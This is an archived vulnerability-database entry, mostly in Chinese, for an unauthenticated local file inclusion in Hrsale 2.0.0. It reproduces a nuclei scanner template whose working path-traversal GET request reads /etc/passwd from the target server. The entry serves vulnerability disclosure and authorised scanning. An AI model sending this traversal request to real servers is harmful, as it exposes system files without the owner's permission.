---
title: 'hrsale-unauthenticated-lfi: Hrsale 2.0.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hrsale
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hrsale-unauthenticated-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Y8wY2cZKssieBB7IUJoir_9yFfP7NuBnMI3mKMAIVTD21oH5CCat6r9TxCzUhMeYozklN1dkd3aC5p1DKSbgXYiAeOzB94MCgABxOY5jXjOzeg
references:
- https://www.exploit-db.com/exploits/48920
- https://cxsecurity.com/issue/WLB-2020100137
- https://neosense.com/exploits/show/44539
- https://app.opencve.io/cve/?vendor=hrsale_project
---

# hrsale-unauthenticated-lfi: Hrsale 2.0.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y8wY2cZKssieBB7IUJoir_9yFfP7NuBnMI3mKMAIVTD21oH5CCat6r9TxCzUhMeYozklN1dkd3aC5p1DKSbgXYiAeOzB94MCgABxOY5jXjOzeg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hrsale
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hrsale 2.0.0 is vulnerable to local file inclusion. This exploit allow you to download any readable file from server without permission and login session

## PoC

```yaml
id: hrsale-unauthenticated-lfi

info:
  name: Hrsale 2.0.0 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Hrsale 2.0.0 is vulnerable to local file inclusion. This exploit allow you to download any readable file from server without permission and login session
  reference:
    - https://www.exploit-db.com/exploits/48920
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: hrsale,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/download?type=files&filename=../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100cdf75ae490982a4c99383d2a2b2907ba5110356a5ca39b120b2b1c596b4667ea02204291a0b83edfb9df67d90e142034fba2d89bf644849ee6224e3fdc23895f65b1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hrsale-unauthenticated-lfi-hrsale-2-0-0-local-file-inclusion.yaml`](../../pocs/2025/2025_hrsale-unauthenticated-lfi-hrsale-2-0-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hrsale-unauthenticated-lfi.yaml
- https://www.exploit-db.com/exploits/48920
- https://cxsecurity.com/issue/WLB-2020100137
- https://neosense.com/exploits/show/44539
- https://app.opencve.io/cve/?vendor=hrsale_project
